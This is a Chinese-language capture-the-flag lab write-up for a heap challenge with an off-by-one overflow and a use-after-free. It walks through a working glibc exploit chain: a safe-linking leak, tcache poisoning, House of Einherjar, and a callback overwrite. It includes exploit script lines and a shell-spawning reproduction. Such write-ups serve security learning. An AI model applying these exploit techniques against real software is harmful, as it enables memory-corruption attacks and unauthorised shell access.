# 08-offbyone

## 漏洞在哪
- 洞 1：off-by-one（差一字节溢出）——`chal.c:28` 的 `add` 用 `read(0, buf, size + 1)` 多读 1 字节，`chal.c:29` `memcpy(p[idx], buf, size + 1)` 把多出来的字节写进下一块 `size` 字段的最低字节。`edit`（`chal.c:37-38`）同理。
- 洞 2：UAF（释放后未清空指针）——`free(p[idx])` 后不清 `p[idx]`（`chal.c:32`），`edit`/`show` 不检查块是否已释放，可以读写已释放 chunk 的 `fd`/`key`。

## 为什么能利用
free(2..8) 填满 tcache 0x100 → UAF `show(2)` 泄露 `heap_shift` → 用 UAF 改小 tcache 0x20 块的 `fd` 指向 `callback` 附近 → off-by-one + 伪造前块，让 `free(1)` 走 unlink 合并进 unsorted（House of Einherjar，验证用） → 两次 `malloc(0x17)` 分配到 `0x404050` 写 `callback = win` → `trigger()` 拿 shell。

## 关键机制

### 1. 块大小与布局
- `malloc(0x28)` → chunk `0x30`；用户可用 0x28 字节（下一块 `prev_size` 借给本块用户区）；第 0x29 个字节落在下一块 `size` 最低字节。
- `malloc(0xf8)` → chunk `0x100`；`malloc(0x17)` → chunk `0x20`（usable 0x18）。
- 实测偏移（固定）：`tcache_perthread_struct` 占 `heap_base+0x10` 起 0x290（内容 0x280 + 头 0x10）→ A 的 chunk 头 = `heap_base+0x2a0`，`p[0]=+0x2b0`；B 头 `+0x2d0`，`p[1]=+0x2e0`；`callback=0x404060`、`win=0x401256`、`stdout=0x404068`。

### 2. off-by-one 与 unlink 合并（House of Einherjar）
- 清 B 的 `size` 最低字节：`0x101 → 0x100`，**P 位（PREV_INUSE）变 0**，glibc 认为前一块 A 空闲。
- 但 B 的 `prev_size` 字段在 A 用户区末尾（`p[0]+0x20`），会被 A 的输入覆盖；所以 `edit(0, ...)` 精确写：`fd=A_head`、`bk=A_head`、16 个 'A'、`prev_size=0x30`、最后一字节 `0x00`。
- 要让 `free(B)` 不走 tcache：先 `free(2..8)` 填满 tcache 的 0x100 档（7 个）。
- `free(1)`：P=0 → 用 `prev_size=0x30` 算 A 头 → `unlink_chunk(A)` 检查 `fd->bk == p` 且 `bk->fd == p`；`fd=bk=A_head` 时都等于 A_head ✓ → 合并 A+B（0x130）进 unsorted bin。
- 合并后悬垂指针 `p[0]` 的前 16 字节被写成 unsorted bin 的 `fd`/`bk` = `main_arena+96`（libc 地址），可 `show(0)` 验证。

### 3. safe-linking 与泄露
- 存的 `fd = next ^ (fd 字段地址 >> 12)`。链尾块 `next=NULL`，所以存进去的是 `块地址 >> 12 = 堆页号`。
- `free(2..8)` 后 2 号块在链尾；`show(2)` 读 3 字节，`u64(leak.ljust(8, b'\x00'))` 得 `heap_shift`，`heap_base = heap_shift << 12`。

### 4. 为什么用小 size 0x17、target 选 0x404050
- `tcache_get` 取出块时写 `e->key = 0` 到 `e+8`。若 target=`callback`（0x404060），`0x404068` 是 `stdout` 的 COPY 重定位，被清零后下一次 `printf` SIGSEGV；退 0x10 选 `0x404050`（16 对齐），`0x404058` 是 `__dso_handle`，无害。
- `add` 要写 `size+1` 字节：size=0x17 → 写 0x18 字节，从 `0x404050` 写到 `0x404067`，不碰 `0x404068` 的 stdout；若用 0x100 的块要写 0xf9 字节，会砸掉 stdout 及之后。
- payload `b'A'*0x10 + p64(win)[:3] + b'\x00'*5`：16 字节填充到 `0x404060` 的 callback，写 `0x401256`（非 PIE 高位为 0）。

## 利用步骤
1. `add(0,0x28,b'a'*0x29)`、`add(1,0xf8,b'b'*0xf9)`、`for i in 2..8: add(i,0xf8,b'c'*0xf9)`：准备 A、B 和 7 个填充块。
2. `for i in 2..8: free(i)`：填满 tcache 0x100（[7]），链 8→7→…→2。
3. `leak=show(2)` → `heap_shift=u64(leak.ljust(8,b'\x00'))`、`heap_base=heap_shift<<12`、`A_head=heap_base+0x2a0`。
4. `add(9,0x17,b'c'*0x18)`、`add(8,0x17,b'd'*0x18)`（槽 8 复用悬空指针）→ `free(9); free(8)` → tcache 0x20 链 8→9，count=2。
5. `edit(8, p64(0x404050 ^ heap_shift) + b'\x00'*0x10)`：UAF 改 8 的 `fd` → 链变 8→0x404050。
6. `edit(0, p64(A_head)+p64(A_head)+b'A'*0x10+p64(0x30)+b'\x00')`：伪造 A 的 fd/bk、B 的 prev_size、清 B 的 P 位。
7. `free(1)`：合并 A+B 进 unsorted bin（`show(0)` 可读 `main_arena+96`）。
8. `add(9,0x17,b'x'*0x18)` 取走 8 号块，tcache 头变 target；`add(9,0x17, b'A'*0x10+p64(win)[:3]+b'\x00'*5)` 让 malloc 返回 0x404050，把 `win` 写到 `callback` → `trigger()` → `p.interactive()` → `id`。

## 脚本关键行
```python
leak = show(2)                                   # UAF 读链尾 fd（加密 NULL）
heap_shift = u64(leak.ljust(8, b'\x00'))         # 补成 8 字节再按小端转整数
heap_base = heap_shift << 12
A_head = heap_base + 0x2a0                       # gdb 量出的固定偏移
edit(8, p64(0x404050 ^ heap_shift) + b'\x00'*0x10)  # tcache poisoning 改 fd
edit(0, p64(A_head)+p64(A_head)+b'A'*0x10+p64(0x30)+b'\x00')
free(1)                                          # 合并进 unsorted（P 位=0 + unlink 过）
add(9, 0x17, b'x'*0x18)                          # 取走 8 号块，tcache 头=target
add(9, 0x17, b'A'*0x10 + p64(win)[:3] + b'\x00'*5)  # malloc 返回 0x404050，写 callback
trigger()
```

## 踩坑记录
1. 现象：`free(): invalid size`（SIGABRT）→ 原因：C 字符串写成 `"x\30x\00..."`，转义错（应 `\x30`、`\x00`；`\30` 是八进制 030）→ 定位：看 gdb bt 停在 `_int_free` → 改用 `memcpy` + 正确的 `\x30`/`\x00`。
2. 现象：改完转义后 `unlink_chunk` 处 SIGSEGV（`p=0x405290`）→ 原因：A 的 fd/bk 还是 `0x4141...`，unlink 检查解引用野指针 → 把 fd/bk 都指向 A 头 `p[0]-0x10`。
3. 现象：运行中卡在 `add` 后没有菜单 → 原因：`read(size+1)` 要多读 1 字节，发送内容长度必须正好 `size+1`；`sendlineafter` 的 `\n` 被下一次 `scanf` 跳过。
4. 现象：`NameError: name 'heap' is not defined` → 原因：脚本写成 `heap.shift`（应为 `heap_shift`）→ 改后 WSL 验证拿到 shell。

## 防护为什么没起作用
- `-no-pie`：地址固定，`callback`/`win` 不用泄露 PIE 基址。
- `-fno-stack-protector`：本题是堆上的 off-by-one + UAF，不走栈返回地址，栈保护无关。
- 漏洞本质：off-by-one 清 P 位 + UAF 改 tcache fd；safe-linking 靠 `show` 读 FD 解出 `heap_shift` 绕过；heap 上检查本来就不防链表篡改。

## 复现
```bash
cd /mnt/d/code/c/pwn-lab/solves
python3 08.py
# 出现 $ 后输入 id
```
预期：`uid=1001(sunziyi) gid=1002(sunziyi) groups=1002(sunziyi),27(sudo)`。
